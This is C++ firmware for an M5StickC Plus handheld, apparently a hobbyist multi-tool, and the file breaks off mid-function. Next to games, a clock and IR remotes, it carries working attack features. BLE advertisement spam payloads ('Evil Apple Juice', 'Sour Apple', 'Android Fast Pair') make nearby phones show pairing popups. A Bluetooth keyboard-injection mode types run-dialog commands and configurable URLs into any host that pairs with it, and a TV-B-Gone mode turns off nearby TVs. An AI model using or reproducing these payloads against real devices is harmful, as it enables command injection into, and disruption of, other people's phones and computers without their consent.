#include <M5StickCPlus.h>
#include <IRremoteESP8266.h>
#include <IRsend.h>
#include <FS.h>
#include <LittleFS.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <BleKeyboard.h> // Ensure you have installed the library by T-vK
#include <BLEDevice.h>
// compact slot port (smaller replacement for OpenELAB import)
#include "slot_port.h"
// TV-B-Gone / IR integration (self-contained sender in `src/tvbgone.h`)
#include "tvbgone.h"
#include "theme.h"

// --- CONFIG ---
const uint16_t kIrLed = 26;
IRsend irsend(kIrLed);

WebServer server(80);
DNSServer dnsServer;
const byte DNS_PORT = 53;
IPAddress apIP(192, 168, 4, 1);

BleKeyboard bleKeyboard("connect for fun", "M5Stack", 100);
BleKeyboard bleMedia("connect for fun", "M5Stack", 100);

// --- THEME (defined in theme.h) ---
uint16_t currentTheme = 0x07E0; // Matrix Green (default theme)
uint16_t currentDark = 0x0200;
uint16_t currentBg = BLACK;
uint16_t currentText = 0x07E0;
const char* THEME_FILE = "/theme.cfg";

// --- TOAST NOTIFICATION ---
String toastMessage = "";
unsigned long toastEndTime = 0;

// --- BLUETOOTH ICON BITMAP (10x8) ---
const uint8_t btIcon[10] = {
  0b00010000,
  0b00011000,
  0b01010100,
  0b00110100,
  0b00011000,
  0b00110100,
  0b01010100,
  0b00011000,
  0b00010000,
  0b00000000
};

// --- SPRITE BUFFER ---
TFT_eSprite canvas = TFT_eSprite(&M5.Lcd);

// --- STATE ---
enum State { MAIN_MENU, IR_MENU, FILE_BROWSER, REMOTE_CONTROL, CLOCK_APP, SLOT_GAME, PONG_GAME, THEME_MENU, WIFI_MODE, BLE_MENU, BLE_SPAM_MENU, BLE_KEYBOARD_MENU, BLE_MEDIA_ACTIVE, BLE_ATTACK_ACTIVE, PLACEHOLDER, UPLOADING };
State currentState = MAIN_MENU;

// Data
struct IrCmd { String name; String proto; uint64_t code; int bits; };
IrCmd irCommands[150]; 
String fileList[50];   
int totalFiles = 0;
int totalCmds = 0;

// Navigation
int selectedIndex = 0;
int scrollOffset = 0; 
String currentFileName = "";

// MENU ITEMS
const char* mainMenuItems[] = { "IR Remotes", "Clock", "Slots", "Pong", "Theme", "WiFi", "Bluetooth" };
int mainMenuCount = 7;
const char* irMenuItems[] = { "File Browser", "TV-B-Gone" };
int irMenuCount = 2;
const char* bleMenuItems[] = { "Media Remote", "Keyboard Attacks", "Device Spam" };
int bleMenuCount = 3;
const char* keyboardMenuItems[] = { "Screenshot", "Rapid Fire", "Open Google", "Rick Roll" };
int keyboardMenuCount = 4;
const char* spamMenuItems[] = { "Evil Apple Juice", "Sour Apple", "Android Fast Pair" };
int spamMenuCount = 3;

// Timing
RTC_TimeTypeDef RTC_TimeStruct;
unsigned long lastUpdate = 0;
unsigned long lastIrFire = 0;
unsigned long confirmationEndTime = 0;

// Slot Machine
int credits = 100; bool isSpinning = false; unsigned long spinStart = 0;
int slots[3] = {7, 7, 7}; int stopIndex = 0; String statusMsg = "BET: 10";
bool winAnimationActive = false; unsigned long winAnimationEnd = 0;
int bet = 10;
// Manual-stop slot state (adapted from OpenELAB behavior)
enum SlotsState { SLOTS_INIT, SLOTS_RUNNING, SLOTS_STOPPING, SLOTS_FLUSH, SLOTS_HIGHSCORE };
SlotsState slotsState = SLOTS_INIT;
int stopStage = 0; // which column will be stopped next
unsigned long flushTick = 0; int flushCount = 0;
// High score UI long-press detection
unsigned long btnBPressStart = 0;
bool btnBPressActive = false;

// BLE pairing long-press helpers
unsigned long bleBtnAPressStart = 0;
bool bleBtnAPressActive = false;
unsigned long bleBtnBPressStart = 0;
bool bleBtnBPressActive = false;

// Improved reel physics
const int REEL_COUNT = 3;
const int SYMBOL_COUNT = 10;
const float SYMBOL_ANGLE = 360.0f / SYMBOL_COUNT;
float reelAngle[REEL_COUNT] = {0,0,0};
float reelVel[REEL_COUNT] = {0,0,0}; // degrees per second
float reelAcc[REEL_COUNT] = {0,0,0}; // degrees per second^2
enum ReelState { R_STOPPED, R_SPINNING, R_BRAKING };
ReelState reelState[REEL_COUNT] = { R_STOPPED, R_STOPPED, R_STOPPED };
int reelIndex[REEL_COUNT] = {0,0,0};

// High score persistence
int highScore = 0;
const char* HIGHSCORE_FILE = "/highscore.txt";

// --- BLE ATTACK VARS ---
int currentAttackType = 0;
BLEAdvertising *pAdvertising;
std::string bleSpamPayloads[] = {
  "\x18\xff\x75\x00\x09\x06\x04\x03\x02\x01\x04\x03\x02\x01\x04\x03\x02\x01\x04\x03\x02\x01\x04\x03\x02\x01", // Evil Apple Juice
  "\x1e\xff\x4c\x00\x07\x19\x01\x0a\x20\x63\x38\x64\x33\x31\x37\x35\x63\x39\x31\x64\x34\x34\x62\x33\x31\x30\x31", // Sour Apple
  "\x15\xff\x75\x00\x42\x0e\x01\x06\x03\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c" // Android Fast Pair
};

// --- FORWARD DECLARATIONS ---
void renderMainMenu();
void renderListMenu();
void renderClock();
void renderWiFi();
void renderBleMenu(String title, const char* items[], int itemCount);
void updateSlotGame();
void drawStatusBar(String title);
void drawBattery(int x, int y);
void stopWiFi();
void loadFileList();
void loadFileCommands(String filename);
void handleFileUpload();
// Additional forward declarations (functions used before their definitions)
void handleSerialCommands();
void renderMediaRemote();
void renderBleAttackScreen();
void renderThemeMenu();
void showToast(String msg);
void drawToast();
void stopBle();
void goBack();
void moveCursor();
void moveCursorBack();
void handleSelect();
void fireIR(int index);
void fireAll();
void startWiFi();
void startMediaRemote();
void startKeyboardAttack();
void startSpamAttack();
void startTVBGone();
String cfg_get_string(const String &path, const String &key, const String &def);
int cfg_get_int(const String &path, const String &key, int def);
void openUrlForOs(const String &os, const String &url);
void readHighScore();
void writeHighScore();
void updatePong();

// --- SLOT GAME: delegate to compact slot module ---
void updateSlotGame() {
  slot_port_update();
}

void handleFileUpload() {
  // Handle file uploads from the web UI and save them to LittleFS.
  HTTPUpload& upload = server.upload();
  if (upload.status == UPLOAD_FILE_START) {
    String filename = upload.filename;
    if (!filename.startsWith("/")) filename = "/" + filename;
    // create directories if needed (LittleFS does not require explicit dirs)
    Serial.printf("Upload Start: %s\n", filename.c_str());
    File f = LittleFS.open(filename, "w");
    if (f) f.close();
  } else if (upload.status == UPLOAD_FILE_WRITE) {
    String filename = upload.filename;
    if (!filename.startsWith("/")) filename = "/" + filename;
    File f = LittleFS.open(filename, "a");
    if (f) {
      f.write(upload.buf, upload.currentSize);
      f.close();
    }
  } else if (upload.status == UPLOAD_FILE_END) {
    String filename = upload.filename;
    if (!filename.startsWith("/")) filename = "/" + filename;
    Serial.printf("Upload Finished: %s (%u bytes)\n", filename.c_str(), (unsigned int)upload.totalSize);
  }
}

// --- High score helpers ---
void readHighScore() {
  if (LittleFS.exists(HIGHSCORE_FILE)) {
    File f = LittleFS.open(HIGHSCORE_FILE, "r");
    if (f) {
      String s = f.readString();
      highScore = s.toInt();
      f.close();
    }
  }
}

void writeHighScore() {
  File f = LittleFS.open(HIGHSCORE_FILE, "w");
  if (f) {
    f.print(String(highScore));
    f.close();
  }
}

// --- PONG GAME ---
void updatePong() {
  static bool initialized = false;
  static float ballX, ballY, ballVX, ballVY;
  static int playerY, aiY;
  static int playerScore = 0, aiScore = 0;
  const int paddleW = 4; const int paddleH = 28;
  const float paddleSpeed = 120.0f; // pixels per second

  M5.update();
  unsigned long now = millis();
  static unsigned long last = 0;
  float dt = 0.0f;
  if (last) dt = (now - last) / 1000.0f;
  last = now;

  if (!initialized) {
    playerY = 60; aiY = 60; playerScore = 0; aiScore = 0;
    ballX = 120; ballY = 68; ballVX = 140; ballVY = 90; initialized = true;
  }

  // Player controls (A up, B down)
  if (M5.BtnA.isPressed()) playerY -= (int)(paddleSpeed * dt);
  if (M5.BtnB.isPressed()) playerY += (int)(paddleSpeed * dt);
  if (playerY < 0) playerY = 0; if (playerY > 135 - paddleH) playerY = 135 - paddleH;

  // Simple AI follows ball with limited speed
  if (aiY + paddleH/2 < ballY) aiY += (int)(paddleSpeed * 0.85f * dt);
  if (aiY + paddleH/2 > ballY) aiY -= (int)(paddleSpeed * 0.85f * dt);
  if (aiY < 0) aiY = 0; if (aiY > 135 - paddleH) aiY = 135 - paddleH;

  // Ball physics
  ballX += ballVX * dt; ballY += ballVY * dt;
  // top/bottom bounce
  if (ballY <= 2) { ballY = 2; ballVY = -ballVY; }
  if (ballY >= 133) { ballY = 133; ballVY = -ballVY; }

  // Player paddle collision (left)
  if (ballX <= 10 + paddleW && ballX >= 6) {
    if (ballY >= playerY && ballY <= playerY + paddleH) {
      ballX = 10 + paddleW; ballVX = fabs(ballVX);
      // add spin
      float hit = ((ballY - (playerY + paddleH/2)) / (paddleH/2));
      ballVY += hit * 80;
    }
  }
  // AI paddle collision (right)
  if (ballX >= 240 - 10 - paddleW && ballX <= 240 - 6) {
    if (ballY >= aiY && ballY <= aiY + paddleH) {
      ballX = 240 - 10 - paddleW; ballVX = -fabs(ballVX);
      float hit = ((ballY - (aiY + paddleH/2)) / (paddleH/2));
      ballVY += hit * 80;
    }
  }

  // scoring
  if (ballX < 0) { aiScore++; ballX = 120; ballY = 68; ballVX = 140; ballVY = 90; }
  if (ballX > 240) { playerScore++; ballX = 120; ballY = 68; ballVX = -140; ballVY = 90; }

  // render
  canvas.fillSprite(currentBg);
  drawStatusBar("PONG");
  // draw midline
  for (int y=30; y<120; y+=8) canvas.drawFastVLine(120, y, 4, currentDark);
  // paddles
  canvas.fillRect(6, playerY, paddleW, paddleH, currentTheme);
  canvas.fillRect(240-6-paddleW, aiY, paddleW, paddleH, currentTheme);
  // ball
  canvas.fillRect((int)ballX - 2, (int)ballY - 2, 4, 4, currentText);
  // scores
  canvas.setTextColor(currentTheme); canvas.setTextSize(2);
  canvas.drawString(String(playerScore), 40, 34);
  canvas.drawRightString(String(aiScore), 200, 34, 1);
  canvas.pushSprite(0,0);
}

// --- SETUP ---
void setup() {
  M5.begin();
  M5.Lcd.setRotation(3);
  randomSeed(analogRead(0));
  
  canvas.createSprite(240, 135);
  canvas.setTextSize(2);
  
  irsend.begin();
  Serial.begin(115200);

  if(!LittleFS.begin(true)) {
    canvas.fillSprite(RED); canvas.drawString("FS Error", 10, 10); canvas.pushSprite(0,0); while(1);
  }
  // Load persistent high score
  readHighScore();
  // Load theme from LittleFS if present
  loadTheme();
  
  renderMainMenu();
}

void loop() {
  M5.update(); 
  handleSerialCommands();
  
  // Refresh Screen (30 FPS)
  if (millis() - lastUpdate > 33) {
    if (currentState == CLOCK_APP) renderClock();
    else if (currentState == SLOT_GAME) updateSlotGame();
    else if (currentState == PONG_GAME) updatePong();
    else if (currentState == THEME_MENU) renderThemeMenu();
    else if (currentState == WIFI_MODE) renderWiFi();
    else if (currentState == IR_MENU) renderBleMenu("IR REMOTES", irMenuItems, irMenuCount);
    else if (currentState == BLE_MENU) renderBleMenu("BLUETOOTH", bleMenuItems, bleMenuCount);
    else if (currentState == BLE_SPAM_MENU) renderBleMenu("DEVICE SPAM", spamMenuItems, spamMenuCount);
    else if (currentState == BLE_KEYBOARD_MENU) renderBleMenu("KEYBOARD ATTACKS", keyboardMenuItems, keyboardMenuCount);
    else if (currentState == BLE_MEDIA_ACTIVE) renderMediaRemote();
    else if (currentState == BLE_ATTACK_ACTIVE) renderBleAttackScreen();
    else if (currentState == MAIN_MENU) renderMainMenu();
    else renderListMenu(); 
    lastUpdate = millis();
  }

  // GLOBAL BACK BUTTON
  if (M5.Axp.GetBtnPress() == 2) { 
    if (currentState == WIFI_MODE) stopWiFi();
    if (currentState == BLE_ATTACK_ACTIVE || currentState == BLE_MEDIA_ACTIVE) stopBle();
    goBack();
    return;
  }

  // Handle modes that have their own loop/controls
  // Allow BLE menus (navigation) to process button events so they can scroll/select
  if (currentState != MAIN_MENU && currentState != IR_MENU && currentState != FILE_BROWSER && currentState != REMOTE_CONTROL
      && currentState != BLE_MENU && currentState != BLE_KEYBOARD_MENU && currentState != BLE_SPAM_MENU) return;

  // --- GENERAL UI CONTROLS ---
  if (M5.BtnB.wasPressed()) { moveCursor(); }
  if (M5.Axp.GetBtnPress() == 1) { moveCursorBack(); } // Power button single press = back in carousel
  if (M5.BtnA.wasPressed()) { handleSelect(); }
  
  if (currentState == REMOTE_CONTROL) {
     String check = currentFileName; check.toUpperCase();
      if (check.indexOf("UNIVERSAL") >= 0) {
        if (M5.BtnA.isPressed()) {
         if (millis() - lastIrFire > 100) { fireUniversalFile(currentFileName); lastIrFire = millis(); }
        }
      } else {
        if (M5.BtnA.isPressed()) {
         if (millis() - lastIrFire > 100) { fireIR(selectedIndex); lastIrFire = millis(); }
        }
      }
  }

  // BLE menu long-press handling: long-press A to toggle keyboard pairing, long-press B to toggle media pairing
  if (currentState == BLE_MENU) {
    // A button long-press
    if (M5.BtnA.isPressed()) {
      if (!bleBtnAPressActive) { bleBtnAPressActive = true; bleBtnAPressStart = millis(); }
    } else {
      if (bleBtnAPressActive) {
        unsigned long dur = millis() - bleBtnAPressStart;
        bleBtnAPressActive = false;
        if (dur > 800) {
          if (bleKeyboard.isConnected()) { bleKeyboard.end(); showToast("Keyboard off"); }
          else { bleKeyboard.begin(); showToast("Pairing keyboard"); }
        }
      }
    }

    // B button long-press
    if (M5.BtnB.isPressed()) {
      if (!bleBtnBPressActive) { bleBtnBPressActive = true; bleBtnBPressStart = millis(); }
    } else {
      if (bleBtnBPressActive) {
        unsigned long dur = millis() - bleBtnBPressStart;
        bleBtnBPressActive = false;
        if (dur > 800) {
          if (bleMedia.isConnected()) { bleMedia.end(); showToast("Media off"); }
          else { bleMedia.begin(); showToast("Pairing media"); }
        }
      }
    }
  }
}

// --- LOGIC ---

void moveCursor() {
  int maxItems = 0;
  if (currentState == MAIN_MENU) maxItems = mainMenuCount;
  else if (currentState == IR_MENU) maxItems = irMenuCount;
  else if (currentState == FILE_BROWSER) maxItems = totalFiles;
  else if (currentState == REMOTE_CONTROL) maxItems = totalCmds;
  else if (currentState == THEME_MENU) maxItems = 8; // number of color presets
  else if (currentState == BLE_MENU) maxItems = bleMenuCount;
  else if (currentState == BLE_KEYBOARD_MENU) maxItems = keyboardMenuCount;
  else if (currentState == BLE_SPAM_MENU) maxItems = spamMenuCount;
  
  selectedIndex++;
  if (selectedIndex >= maxItems) { selectedIndex = 0; scrollOffset = 0; }
  
  if (currentState == IR_MENU || currentState == FILE_BROWSER || currentState == REMOTE_CONTROL) {
    if (selectedIndex >= scrollOffset + 4) scrollOffset = selectedIndex - 3;
    if (selectedIndex < scrollOffset) scrollOffset = selectedIndex;
  }
}

void moveCursorBack() {
  int maxItems = 0;
  if (currentState == MAIN_MENU) maxItems = mainMenuCount;
  else if (currentState == IR_MENU) maxItems = irMenuCount;
  else if (currentState == FILE_BROWSER) maxItems = totalFiles;
  else if (currentState == REMOTE_CONTROL) maxItems = totalCmds;
  else if (currentState == THEME_MENU) maxItems = 8;
  else if (currentState == BLE_MENU) maxItems = bleMenuCount;
  else if (currentState == BLE_KEYBOARD_MENU) maxItems = keyboardMenuCount;
  else if (currentState == BLE_SPAM_MENU) maxItems = spamMenuCount;
  
  selectedIndex--;
  if (selectedIndex < 0) { selectedIndex = maxItems - 1; scrollOffset = (maxItems > 4) ? maxItems - 4 : 0; }
  
  if (currentState == IR_MENU || currentState == FILE_BROWSER || currentState == REMOTE_CONTROL) {
    if (selectedIndex < scrollOffset) scrollOffset = selectedIndex;
    if (selectedIndex >= scrollOffset + 4) scrollOffset = selectedIndex - 3;
  }
}

void handleSelect() {
  if (currentState == MAIN_MENU) {
    if (selectedIndex == 0) { currentState = IR_MENU; selectedIndex = 0; }
    else if (selectedIndex == 1) currentState = CLOCK_APP; 
    else if (selectedIndex == 2) {
      currentState = SLOT_GAME; statusMsg = "BET: 10"; credits = 100;
      // initialize slot game state
      slotsState = SLOTS_INIT;
      stopStage = 0; isSpinning = false;
      for (int i = 0; i < REEL_COUNT; i++) { reelState[i] = R_STOPPED; reelVel[i] = 0; reelAcc[i] = 0; reelAngle[i] = 0; reelIndex[i] = 0; slots[i]=0; }
      btnBPressActive = false; btnBPressStart = 0;
    }
    else if (selectedIndex == 3) { currentState = PONG_GAME; }
    else if (selectedIndex == 4) { currentState = THEME_MENU; selectedIndex = 0; }
    else if (selectedIndex == 5) startWiFi();
    else if (selectedIndex == 6) { currentState = BLE_MENU; selectedIndex = 0; }
      else { currentState = PLACEHOLDER; }        
  }
  else if (currentState == IR_MENU) {
    if (selectedIndex == 0) loadFileList();
    else if (selectedIndex == 1) startTVBGone();
  }
  else if (currentState == BLE_MENU) {
    if (selectedIndex == 0) startMediaRemote();
    else if (selectedIndex == 1) { currentState = BLE_KEYBOARD_MENU; selectedIndex = 0; }
    else if (selectedIndex == 2) { currentState = BLE_SPAM_MENU; selectedIndex = 0; }
  }
  else if (currentState == THEME_MENU) {
    // apply selected preset
    uint16_t colors[] = { 0x07E0, 0x001F, 0xF800, 0xFD20, 0x780F, 0x07FF, 0xFC00, 0xF81F };
    if (selectedIndex >= 0 && selectedIndex < 8) {
      currentTheme = colors[selectedIndex];
      currentText = currentTheme;
      uint8_t r = (currentTheme >> 11) & 0x1F;
      uint8_t g = (currentTheme >> 5) & 0x3F;
      uint8_t b = currentTheme & 0x1F;
      r = max(0, r - 3);
      g = max(0, g - 6);
      b = max(0, b - 3);
      currentDark = (r << 11) | (g << 5) | b;
      saveTheme();
      showToast("Theme saved!");
      // return to main menu
      currentState = MAIN_MENU; selectedIndex = 0;
    }
  }
  else if (currentState == BLE_KEYBOARD_MENU) {
    currentAttackType = selectedIndex;
    startKeyboardAttack();
  }
  else if (currentState == BLE_SPAM_MENU) {
    currentAttackType = selectedIndex;
    startSpamAttack();
  }
  else if (currentState == FILE_BROWSER) {
    loadFileCommands(fileList[selectedIndex]);
  }
  else if (currentState == REMOTE_CONTROL) {
    String check = currentFileName; check.toUpperCase();
    if (check.indexOf("UNIVERSAL") >= 0) fireAll();
  }
}

void goBack() {
  if (currentState == REMOTE_CONTROL) { loadFileList(); } 
  else if (currentState == FILE_BROWSER) { currentState = IR_MENU; selectedIndex = 0; }
  else if (currentState == IR_MENU) { currentState = MAIN_MENU; selectedIndex = 0; }
  else if (currentState == BLE_KEYBOARD_MENU || currentState == BLE_SPAM_MENU) { currentState = BLE_MENU; selectedIndex = 0; }
  else { currentState = MAIN_MENU; selectedIndex = 0; scrollOffset = 0; }
}

// --- BLUETOOTH LOGIC ---
void stopBle() {
  if (bleKeyboard.isConnected()) bleKeyboard.end();
  if (bleMedia.isConnected()) bleMedia.end();
  if (pAdvertising != nullptr) {
    pAdvertising->stop();
    BLEDevice::deinit(false); // Use false to not fully shut down BLE stack if we might reuse it
  }
}

void startMediaRemote() {
  currentState = BLE_MEDIA_ACTIVE;
  bleMedia.begin();
}

void startTVBGone() {
  // Show simple status screen, then run the fast TV-B-GONE sequence (blocking)
  currentState = PLACEHOLDER;
  canvas.fillSprite(currentBg);
  drawStatusBar("TV-B-GONE");
  canvas.setTextColor(currentTheme);
  canvas.drawCentreString("SENDING...", 120, 60, 1);
  canvas.pushSprite(0,0);
  delay(200);

  // Configure very fast mode and run
  tvbgone_set_gap_ms(5);
  tvbgone_send_fast_repeats(2);
  tvbgone_send_fast();

  // Return to main menu when done
  statusMsg = "TV-B-GONE DONE";
  currentState = MAIN_MENU;
}

void startKeyboardAttack() {
  currentState = BLE_ATTACK_ACTIVE;
  statusMsg = "Waiting to connect...";
  bleKeyboard.begin();
}

void executeKeyboardAttack() {
  if (!bleKeyboard.isConnected()) return;

  statusMsg = "Injecting...";
  delay(1000); // Wait for connection to stabilize

  if (currentAttackType == 0) { // Screenshot
    bleKeyboard.press(KEY_LEFT_GUI);
    bleKeyboard.press(KEY_LEFT_SHIFT);
    bleKeyboard.press('s');
    delay(100);
    bleKeyboard.releaseAll();
  }
  else if (currentAttackType == 1) { // Rapid Fire (configurable via /rapid_fire.cfg)
    const int HARD_MAX = 500;
    // defaults
    char c = 'a';
    int repeats = 20;
    int gap = 50;
    String os = "WINDOWS";
    // read config if present
    if (LittleFS.exists("/rapid_fire.cfg")) {
      String sc = cfg_get_string("/rapid_fire.cfg", "CHAR", "a");
      if (sc.length() > 0) c = sc.charAt(0);
      repeats = cfg_get_int("/rapid_fire.cfg", "REPEATS", repeats);
      gap = cfg_get_int("/rapid_fire.cfg", "GAP_MS", gap);
      os = cfg_get_string("/rapid_fire.cfg", "OS", os);
    }
    if (repeats < 1) repeats = 1;
    if (repeats > HARD_MAX) repeats = HARD_MAX;
    if (gap < 0) gap = 0;

    // If config requests opening a URL as part of the payload (OPEN_URL key), perform that first
    if (LittleFS.exists("/rapid_fire.cfg")) {
      String url = cfg_get_string("/rapid_fire.cfg", "OPEN_URL", "");
      if (url.length() > 0) {
        openUrlForOs(os, url);
      }
    }

    for (int i = 0; i < repeats; ++i) {
      if (!bleKeyboard.isConnected()) break;
      bleKeyboard.print(c);
      delay(gap);
    }
    bleKeyboard.releaseAll();
  }
  else if (currentAttackType == 2) { // Open Google (single new tab)
    // Open run dialog and type URL (Windows-friendly)
    if (bleKeyboard.isConnected()) {
      statusMsg = "Opening Google...";
      bleKeyboard.press(KEY_LEFT_GUI); bleKeyboard.press('r'); delay(100);
      bleKeyboard.releaseAll(); delay(200);
      bleKeyboard.print("https://www.google.com");
      bleKeyboard.press(KEY_RETURN); delay(100);
      bleKeyboard.releaseAll();
    }
  }
  else if (currentAttackType == 3) { // Rick Roll
    bleKeyboard.press(KEY_LEFT_GUI); bleKeyboard.press('r'); delay(100);
    bleKeyboard.releaseAll(); delay(200);
    bleKeyboard.print("start https://www.youtube.com/watch?v=dQw4w9WgXcQ");
    bleKeyboard.press(KEY_RETURN); delay(100);
    bleKeyboard.releaseAll();
  }
  statusMsg = "ATTACK SENT";
}

void startSpamAttack() {
  currentState = BLE_ATTACK_ACTIVE;
  BLEDevice::init("");
  pAdvertising = BLEDevice::getAdvertising();
  BLEAdvertisementData oAdvertisementData = BLEAdvertisementData();
  oAdvertisementData.addData(bleSpamPayloads[currentAttackType]);
  pAdvertising->setAdvertisementData(oAdvertisementData);
  pAdvertising->start();
  statusMsg = "BROADCASTING...";
}

// --- RENDERERS ---

void renderMainMenu() {
    canvas.fillSprite(currentBg);
    drawStatusBar("MAIN MENU");
    int cardW = 160; int cardH = 90; int cardY = 30; int centerX = (240 - cardW) / 2; 
    canvas.fillRoundRect(-100, cardY + 10, cardW, cardH - 20, 8, currentDark); 
    canvas.fillRoundRect(240 - 60, cardY + 10, cardW, cardH - 20, 8, currentDark); 
    canvas.fillRoundRect(centerX, cardY, cardW, cardH, 8, currentTheme);
    canvas.drawRoundRect(centerX, cardY, cardW, cardH, 8, WHITE);
    canvas.setTextColor(BLACK); canvas.setTextSize(2);
    canvas.drawCentreString(mainMenuItems[selectedIndex], 120, cardY + 35, 1);
    canvas.setTextSize(1); canvas.setTextColor(currentTheme);
    canvas.drawCentreString("A: SELECT | B: NEXT | Pwr: BACK", 120, 125, 1);
    canvas.pushSprite(0,0);
}

void renderBleMenu(String title, const char* items[], int itemCount) {
  canvas.fillSprite(currentBg);
  drawStatusBar(title);

  // Left: menu list (reserve right column for pairing area)
  int itemH = 27; int listTop = 26; int listW = 150;
  for(int i=0; i<itemCount; i++) {
      if(i == selectedIndex) {
        canvas.fillRect(0, listTop + (i*itemH), listW - 5, itemH, currentTheme);
        canvas.setTextColor(BLACK, currentTheme);
      } else {
        canvas.setTextColor(currentTheme, BLACK);
      }
     canvas.drawString(items[i], 10, listTop + (i*itemH) + 5);
  }

  // Right: Pairing area
  int panelX = listW + 5; int panelY = 26; int panelW = 240 - panelX - 5; int panelH = 110;
  canvas.fillRoundRect(panelX, panelY, panelW, panelH, 6, currentDark);
  canvas.drawRoundRect(panelX, panelY, panelW, panelH, 6, currentTheme);
  canvas.setTextSize(1);
  canvas.setTextColor(currentTheme);
  canvas.drawCentreString("PAIRING", panelX + panelW/2, panelY + 6, 1);

  // Keyboard status
  bool kb = bleKeyboard.isConnected();
  bool md = bleMedia.isConnected();
  int textX = panelX + 8; int lineY = panelY + 28;

  if (kb) {
    canvas.fillRect(textX - 2, lineY - 2, panelW - 16, 18, currentTheme);
    canvas.setTextColor(BLACK, currentTheme);
    canvas.drawString("Keyboard: PAIRED", textX, lineY);
  } else {
    canvas.setTextColor(WHITE, currentDark);
    canvas.drawString("Keyboard: Not paired", textX, lineY);
  }

  // Media status
  lineY += 22;
  if (md) {
    canvas.fillRect(textX - 2, lineY - 2, panelW - 16, 18, currentTheme);
    canvas.setTextColor(BLACK, currentTheme);
    canvas.drawString("Media: PAIRED", textX, lineY);
  } else {
    canvas.setTextColor(WHITE, currentDark);
    canvas.drawString("Media: Not paired", textX, lineY);
  }

  // Hint / actions (long-press hints for pairing)
  canvas.setTextColor(currentTheme);
  canvas.setTextSize(1);
  canvas.setTextColor(currentTheme);
  canvas.drawString("Long A: Toggle Keyboard", textX, panelY + panelH - 30);
  canvas.drawString("Long B: Toggle Media", textX, panelY + panelH - 16);

  // restore sprite
  canvas.setTextSize(2);
  canvas.pushSprite(0,0);
}

void renderBleAttackScreen() {
  canvas.fillSprite(currentBg);
  
  bool keyboardAttack = (currentState == BLE_ATTACK_ACTIVE && (currentAttackType < 3));
  bool spamAttack = (currentState == BLE_ATTACK_ACTIVE && (currentAttackType >= 0));

  if (keyboardAttack) {
    if (bleKeyboard.isConnected()) {
      drawStatusBar("ATTACK ACTIVE");
      canvas.setTextColor(currentTheme);
      if (statusMsg == "ATTACK SENT") {
          canvas.drawCentreString("ATTACK SENT!", 120, 60, 1);
      } else {
          executeKeyboardAttack(); // Execute as soon as connected
          canvas.drawCentreString(statusMsg, 120, 60, 1);
      }
    } else {
      drawStatusBar("WAITING");
      canvas.setTextColor(WHITE);
      canvas.drawCentreString("Pair 'connect for fun'", 120, 60, 1);
    }
  } else if (spamAttack) {
      drawStatusBar("SPAM ACTIVE");
      canvas.setTextColor(RED);
      canvas.drawCentreString(statusMsg, 120, 60, 1);
  }
  
  canvas.pushSprite(0,0);
}

void renderMediaRemote() {
  canvas.fillSprite(currentBg);
  drawStatusBar("MEDIA REMOTE");
  if (bleMedia.isConnected()) {
    canvas.setTextColor(currentTheme);
    canvas.drawCentreString("A: Play/Pause | B: Next", 120, 60, 1);
    if(M5.BtnA.wasPressed()) bleMedia.write(KEY_MEDIA_PLAY_PAUSE);
    if(M5.BtnB.wasPressed()) bleMedia.write(KEY_MEDIA_NEXT_TRACK);
  } else {
    canvas.setTextColor(WHITE);
    canvas.drawCentreString("Pair 'connect for fun'", 120, 60, 1);
  }
  canvas.pushSprite(0,0);
}

void renderThemeMenu() {
  // 8 preset chooser
  canvas.fillSprite(currentBg);
  drawStatusBar("THEME");
  const char* names[] = { "Matrix Green", "Blue", "Red", "Amber", "Purple", "Cyan", "Orange", "Pink" };
  uint16_t colors[] = { 0x07E0, 0x001F, 0xF800, 0xFD20, 0x780F, 0x07FF, 0xFC00, 0xF81F };
  int itemH = 13; int top = 28;
  for (int i = 0; i < 8; ++i) {
    int y = top + i * (itemH + 1);
    if (i == selectedIndex) canvas.fillRect(8, y - 1, 224, itemH + 2, currentTheme);
    // swatch
    canvas.fillRoundRect(14, y, 20, itemH, 4, colors[i]);
    canvas.setTextSize(1);
    if (i == selectedIndex) canvas.setTextColor(BLACK, currentTheme);
    else canvas.setTextColor(currentTheme, BLACK);
    canvas.drawString(names[i], 42, y + 2);
  }
  canvas.setTextSize(1);
  canvas.setTextColor(currentTheme);
  canvas.drawCentreString("A: Select | B: Next", 120, 130, 1);
  drawToast();
  canvas.pushSprite(0,0);
}


// --- FILE & IR & OTHER FUNCTIONS (UNCHANGED) ---

void loadFileList() {
  currentState = FILE_BROWSER; selectedIndex = 0; scrollOffset = 0; totalFiles = 0;
  File root = LittleFS.open("/");
  File file = root.openNextFile();
  while(file && totalFiles < 50){
    if(!file.isDirectory()) {
      String fname = String(file.name());
      if(fname.startsWith("/")) fname = fname.substring(1);
      fileList[totalFiles] = fname;
      totalFiles++;
    }
    file = root.openNextFile();
  }
}

void loadFileCommands(String filename) {
  currentFileName = filename; currentState = REMOTE_CONTROL; selectedIndex = 0; scrollOffset = 0; totalCmds = 0;
  File f = LittleFS.open("/" + filename, "r");
  if (!f) return;
  while(f.available() && totalCmds < 150) {
    String line = f.readStringUntil('\n'); line.trim();
    if(line.length() > 0 && line.indexOf(':') > 0) {
      int p1 = line.indexOf(':'); int p2 = line.indexOf(','); int p3 = line.lastIndexOf(',');
      irCommands[totalCmds].name = line.substring(0, p1);
      irCommands[totalCmds].proto = line.substring(p1+1, p2);
      String codeStr = line.substring(p2+1, p3);
      irCommands[totalCmds].code = strtoull(codeStr.c_str(), NULL, 16);
      irCommands[totalCmds].bits = line.substring(p3+1).toInt();
      totalCmds++;
    }
  }
  f.close();
}

decode_type_t getProtocolType(String protoName) {
  protoName.toUpperCase();
  if (protoName == "NEC") return NEC;
  if (protoName == "SAMSUNG") return SAMSUNG;
  if (protoName == "LG") return LG;
  if (protoName == "SONY") return SONY;
  if (protoName == "PANASONIC") return PANASONIC;
  if (protoName == "JVC") return JVC;
  if (protoName == "RC5") return RC5;
  if (protoName == "RC6") return RC6;
  if (protoName == "SHARP") return SHARP;
  return UNKNOWN;
}

void fireIR(int index) {
  decode_type_t type = getProtocolType(irCommands[index].proto);
  uint64_t code = irCommands[index].code;
  int bits = irCommands[index].bits;
  if (type == SHARP) {
    Serial.printf("SHARP: sending raw 0x%llx (%d bits)\n", (unsigned long long)code, bits);
    irsend.sendSharpRaw(code, bits);
    delay(50);
    // Fallback: try interpreting the code as device:command (upper:lower byte)
    uint8_t device = (code >> 8) & 0xFF;
    uint8_t command = code & 0xFF;
